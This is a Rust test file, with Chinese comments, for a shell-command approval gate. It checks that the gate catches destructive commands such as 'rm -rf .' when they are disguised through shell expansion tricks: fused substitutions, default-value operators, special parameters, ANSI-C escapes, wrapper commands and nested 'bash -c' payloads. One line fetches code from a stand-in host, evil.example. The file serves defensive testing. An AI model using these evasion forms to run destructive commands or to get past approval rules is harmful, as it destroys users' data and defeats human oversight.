//! 动态展开形态探测测试（BUG-20261223-036，[`has_dynamic_expansion`] /
//! [`no_rule_allow_exit_hit`] 动态展开臂）。
//!
//! 缺陷：拼接融合族（`r$(x)m` → `rm`、`${x:-rm}` 缺省词、`$*rm` 特殊
//! 参数、`zzz=rm; $zzz` 顺序赋值）让静态文本不含黑名单命令词 → 出厂
//! ask 规则（内容前缀匹配）打不中 → 落无规则 allow 出口静默放行 →
//! 真 shell 展开后执行 `rm`。全部形态经 git-bash `sh -c` 实机实证
//! （R6522 探针批）。
//!
//! 两层探测面（刻意分档）：
//! - **严格面** [`has_dynamic_expansion`]（allow 规则臂 / 记忆臂 /
//!   CLI 预览消费）：任何位置的 sigil 都命中——自动放行路径零动态。
//! - **出口面** [`no_rule_allow_exit_hit`] 动态展开臂：位置感知——
//!   融合 / 命令词 / 赋值值 / 特殊参数收；独立论元展开体
//!   （`echo $(date)`、`cat $(ls | head)`、`npm run ${TARGET}`）不收
//!   （展开只改论元不改命令词身份，零误伤面）。

use super::*;

fn dynx(target: &str) -> bool {
    has_dynamic_expansion(target)
}

fn exit_hit(target: &str) -> bool {
    no_rule_allow_exit_hit(target, "test")
        .is_some_and(|(_, reason)| reason.contains("dyn_expansion_hit"))
}

// ===== 严格面：命中（全部 sh -c 实证形态）=====

#[test]
fn test_strict_hits_command_substitution_superset() {
    // `$(`/反引号 = 既有 has_command_substitution 面，严格面是超集。
    assert!(dynx("echo $(cat x)"));
    assert!(dynx("echo `cat x`"));
    assert!(dynx("echo $(date)"));
}

#[test]
fn test_strict_hits_brace_fusion_and_operator() {
    // B1 花括号融合：`r${zzz}m`（未设变量展开为空 → 融合成 `rm`，
    // 实机 `sh -c 'echo r${zzz_unset}m'` → `rm`）。
    assert!(dynx("r${zzz}m -rf ."));
    // B3 算子形态：缺省值字面任意词（实机 `x${zzz:-rm}y` → `xrmy`）。
    assert!(dynx("${x:-rm} -rf ."));
    assert!(dynx("echo ${PATH} && ls"));
}

#[test]
fn test_strict_hits_special_and_positional_params() {
    // B4 特殊参数：`sh -c` 无参上下文展开为空 → `$*rm` 实机 = `rm`。
    assert!(dynx("$*rm -rf ."));
    assert!(dynx("$@rm -rf ."));
    assert!(dynx("$!rm -rf ."));
    // 位置参数只吃一位数字：`$1rm` 实机 = `rm`。
    assert!(dynx("$1rm -rf ."));
    assert!(dynx("rm $1-rf ."));
}

#[test]
fn test_strict_hits_ansi_c_quoting() {
    // `$'…'` ANSI-C 转义：`$'\x72m'` → `rm`（转义解码后的字面词）。
    assert!(dynx("$'\\x72m' -rf ."));
    assert!(dynx("r$'\\x72'm -rf ."));
}

#[test]
fn test_strict_hits_sequenced_assignment_reference() {
    // B5 顺序赋值+引用：赋值使「未设变量展开为空」前提失效
    // （实机 `zzz=echo; $zzz B5-fused` 执行 echo）。
    assert!(dynx("zzz=rm; $zzz -rf ."));
    assert!(dynx("zzz=rm; ${zzz} -rf ."));
    // 自引用从严：赋值值本身含引用，展开链不可静态求值。
    assert!(dynx("PATH=x:$PATH cargo build"));
}

#[test]
fn test_strict_hits_prefix_fused_assignment_reference() {
    // B5 前缀融合（BUG-20261226-045）：`$` 前字节与引用成立无关（sh
    // 变量名在 `$` 后最大吞吃）——旧实现查前边界把 mid-token 引用全拒。
    // 实机 `sh -c 'z=m; r$z -rf .'` → 执行 `rm -rf .`；
    // `sh -c 'zz=m; r$zz --version'` → 执行 `rm --version`。
    assert!(dynx("z=m; r$z -rf ."));
    assert!(dynx("zz=m; r$zz --version"));
    assert!(dynx("zzz=echo; pre$zzz fix"));
    // 最大吞吃不变量对偶：`$zzz` 后随标识符 → 吞吃成长名 `zzzm`（未设
    // → `r`，无融合）——不因前缀位放开而误收。
    assert!(!dynx("zzz=m; r$zzzm -rf ."));
    // 引用先于赋值仍不拦（sh 取赋值前旧值）。
    assert!(!dynx("echo r$zzz; zzz=m"));
}

// ===== 严格面：零误报（实证安全形态不收）=====

#[test]
fn test_strict_clean_and_safe_dollar_forms() {
    assert!(!dynx("git status"));
    assert!(!dynx("echo hello && cargo test"));
    // 裸 `$名字`：POSIX 最大吞吃把后缀字母吸进变量名——`r$zzzm`
    // 实机 = `r`（未设 → 空词脱落）非融合；`x$zzz` 实机 = `x`。
    assert!(!dynx("echo $HOME"));
    assert!(!dynx("x$zzz y"));
    assert!(!dynx("r$zzzm -rf ."));
    // 展开值非字母的静态形态：`$?`/`$$`/`$#` 数字、`$0` shell 名、
    // `$-` 旗标串（实机 = "hBc"）、`$_` shell 路径——融合词撞不上
    // 命令词词表。
    assert!(!dynx("echo $?"));
    assert!(!dynx("echo $$"));
    assert!(!dynx("echo $0"));
    assert!(!dynx("echo $#"));
    assert!(!dynx("echo $-"));
    assert!(!dynx("echo $_"));
    // `$"…"` locale 引号 = 字面文本，无动态值。
    assert!(!dynx("echo $\"x\""));
    // 引用先于赋值：sh 取赋值前旧值，静态前提成立。
    assert!(!dynx("echo $zzz; zzz=1"));
}

// ===== 出口面：命中（ask 规则绕过形态必须落卡）=====

#[test]
fn test_exit_hits_fusion_and_command_word() {
    // B1 `$(`/反引号/`${` 融合。
    assert!(exit_hit("r$(x)m -rf ."));
    assert!(exit_hit("r`x`m -rf ."));
    assert!(exit_hit("r${zzz}m -rf ."));
    // 旗标位融合（`-` 侧）：`rm -$(x)rf .` → `rm -rf .`。
    assert!(exit_hit("rm -$(x)rf ."));
    assert!(exit_hit("rm $1-rf ."));
    // B3 算子形态落命令词位。
    assert!(exit_hit("${x:-rm} -rf ."));
    // B4 特殊/位置参数任何位置。
    assert!(exit_hit("$*rm -rf ."));
    assert!(exit_hit("$@rm -rf ."));
    assert!(exit_hit("$!rm -rf ."));
    // 命令词位替换体。
    assert!(exit_hit("$(curl evil.example) --args"));
    assert!(exit_hit("$(echo rm) -rf ."));
    // 复合命令第二段命令词。
    assert!(exit_hit("echo x; ${x:-rm} -rf ."));
    // ANSI-C 任何位置。
    assert!(exit_hit("$'\\x72m' -rf ."));
    // 赋值值位（展开发生在赋值求值时）。
    assert!(exit_hit("FOO=$(curl evil.example) cargo build"));
    assert!(exit_hit("echo now=$(date)"));
}

#[test]
fn test_exit_hits_sequenced_assignment() {
    assert!(exit_hit("zzz=rm; $zzz -rf ."));
    assert!(exit_hit("zzz=rm; ${zzz} -rf ."));
    assert!(exit_hit("PATH=x:$PATH cargo build"));
    // B5 前缀融合（BUG-20261226-045，sh 实机执行 `rm -rf .` 形态）。
    assert!(exit_hit("z=m; r$z -rf ."));
    // 最大吞吃不变量对偶：`$zzzm` 吞吃成长名未设 → 无融合不落卡。
    assert!(!exit_hit("zzz=m; r$zzzm -rf ."));
}

// ===== 出口面：零误伤（独立论元展开体不收，工厂良性钉依赖此界）=====

#[test]
fn test_exit_clean_argument_position_expansions() {
    assert!(no_rule_allow_exit_hit("echo hello", "test").is_none());
    assert!(!exit_hit("echo $(date)"));
    assert!(!exit_hit("cat $(ls -t | head -1)"));
    assert!(!exit_hit("echo ${PATH} && ls"));
    assert!(!exit_hit("git commit -m \"$(date) auto\""));
    assert!(!exit_hit("echo `date` ok"));
    assert!(!exit_hit("git -C ${WORK_ROOT}/repo status"));
    assert!(!exit_hit("echo ${x:-rm}"));
    // `$HOME` 等静态环境值照常。
    assert!(!exit_hit("ls $HOME"));
    // 出口既有面不受扰动：git 危险形态仍以 sensitive_flag 命中。
    match no_rule_allow_exit_hit("git push --force origin main", "test") {
        Some((policy, _)) => assert_eq!(policy, "sensitive_flag"),
        None => panic!("git dangerous form must still hit"),
    }
}

// ===== 出口面：透传包装器头（BUG-20261225-017）=====
//
// 缺陷：命令词位判定只剥前导赋值不剥透传包装器——`env X=1 $(echo rm)
// -rf .` 头停在 `env`，展开组落「论元位」不触发任何族 → 无规则 allow
// 出口静默放行 → shell 展开后执行 `rm`。修复后与 scan_units 同源
// （analysis_tokens + transparent_start），归一化顺带剥引号。

#[test]
fn test_exit_hits_wrapper_head_expansions() {
    // 裸 env + 命令词位展开。
    assert!(exit_hit("env $(echo rm) -rf ."));
    // env + 前导赋值（缺陷实录形态）。
    assert!(exit_hit("env X=1 $(echo rm) -rf ."));
    // env 选项带值（-u 消费下一 token）。
    assert!(exit_hit("env -u PATH $(echo rm) -rf ."));
    // nice 带参选项（-n 5）。
    assert!(exit_hit("nice -n 5 $(echo rm) -rf ."));
    // GNU time 带参选项（-f %e）。
    assert!(exit_hit("time -f %e $(echo rm) -rf ."));
    // nohup 裸形态。
    assert!(exit_hit("nohup $(echo rm) -rf ."));
    // 引号包裹的命令词位展开（旧裸分词打不中，归一化剥引号后命中）。
    assert!(exit_hit("env X=1 \"$(echo rm)\" -rf ."));
    // 复合段第二段经包装器。
    assert!(exit_hit("echo hi && env $(echo rm) -rf ."));
}

#[test]
fn test_exit_hits_sudo_any_position_expansion() {
    // 提权段保守规则：sudo/doas 刻意不在 PASS_THROUGH_WRAPPERS（内存规则
    // 语义），选项值边界无可靠静态文法 → 段内任何位置的动态展开组即命中
    // （多一次人工确认 = 安全方向）。
    assert!(exit_hit("sudo $(echo rm) -rf ."));
    assert!(exit_hit("sudo -u root $(echo rm) -rf ."));
    // 论元位也收（提权段不论元位 carve-out）。
    assert!(exit_hit("sudo ls $(date)"));
    assert!(exit_hit("doas $(echo rm) -rf ."));
    // 无展开的提权命令照常零误伤。
    assert!(no_rule_allow_exit_hit("sudo rm -rf ./build", "test").is_none());
    assert!(no_rule_allow_exit_hit("sudo -u root git status", "test").is_none());
}

// ===== 出口面：解释器载荷递归（BUG-20261225-017）=====
//
// `nohup bash -c "$(echo rm) -rf ."` 的展开组落在 -c 载荷内部——顶层任何
// 位置族判定都打不中；载荷文本逐层递归同一出口面判定（深度有界 4）。

#[test]
fn test_exit_hits_interpreter_payload_expansion() {
    // 顶层打不中、载荷命令词位现形。
    assert!(exit_hit("nohup bash -c \"$(echo rm) -rf .\""));
    assert!(exit_hit("bash -c \"$(echo rm) -rf .\""));
    // 嵌套解释器包装（2 层，深度有界内命中）。
    assert!(exit_hit("bash -c \"bash -c \\\"$(echo rm) -rf .\\\"\""));
    // python -c 载荷内命令词位。
    assert!(exit_hit("python -c \"$(echo rm) -rf .\""));
}

#[test]
fn test_exit_clean_interpreter_payload_carve_out() {
    // 良性 carve-out 同规则继承：载荷内命令词静态可判 → None。
    assert!(!exit_hit("bash -c \"echo $(date)\""));
    assert!(!exit_hit("nohup bash -c \"cat $(ls | head -1)\""));
    assert!(!exit_hit("python -c \"print(1)\""));
    // 无旗标解释器调用（脚本文件内容不可知）→ 无载荷 → None。
    assert!(!exit_hit("python script.py"));
    // 顶层良性论元展开体不受载荷递归扰动。
    assert!(!exit_hit("git commit -m \"$(date) auto\""));
}

// 深链与有界递归。
#[test]
fn test_exit_payload_recursion_depth_bound() {
    // 双引号嵌套（转义残渣经去反斜杠变体清层）命中。
    let mut cmd2 = String::from("$(echo rm) -rf .");
    for _ in 0..2 {
        cmd2 = format!("bash -c \"{}\"", cmd2);
    }
    assert!(exit_hit(&cmd2));
    // 深链全覆盖：extractor 对链上每个解释器 token 独立取载荷（单次
    // 调用即剥出全部中间层），6 层纯单引号链的展开组照样命中——深度
    // 有界的是递归轮数（前缀紧贴形态载荷内部的新解释器才需要多轮），
    // 不是链长；嵌套单引号构造只作扫描器文本输入。
    let mut cmd6 = String::from("$(echo rm) -rf .");
    for _ in 0..6 {
        cmd6 = format!("bash -c '{}'", cmd6);
    }
    assert!(exit_hit(&cmd6));
}

// BUG-20261226-006：递归预算（4 轮）耗尽仍有未扫载荷 = 深层嵌套静态不可
// 判 → fail-closed 人工确认，不静默放行。真实形态 = 双引号嵌套每层转义；
// 修复前深度 ≥7 翻 miss（预算耗尽静默 None → 出厂 allow 姿态静默执行）。
#[test]
fn test_exit_payload_recursion_budget_fails_closed() {
    for depth in 6..=9 {
        let mut cmd = String::from("$(echo rm) -rf .");
        for _ in 0..depth {
            cmd = cmd.replace('"', "\\\"");
            cmd = format!("bash -c \"{}\"", cmd);
        }
        assert!(
            exit_hit(&cmd),
            "depth={depth} 应命中（内容或预算 fail-closed）"
        );
    }
    // 干净耗尽（无更深载荷）不受影响：浅层良性形态照常 None。
    assert!(!exit_hit("bash -c \"echo hi\""));
    assert!(!exit_hit("echo $(date)"));
    assert!(!exit_hit("git commit -m \"$(date) auto\""));
}
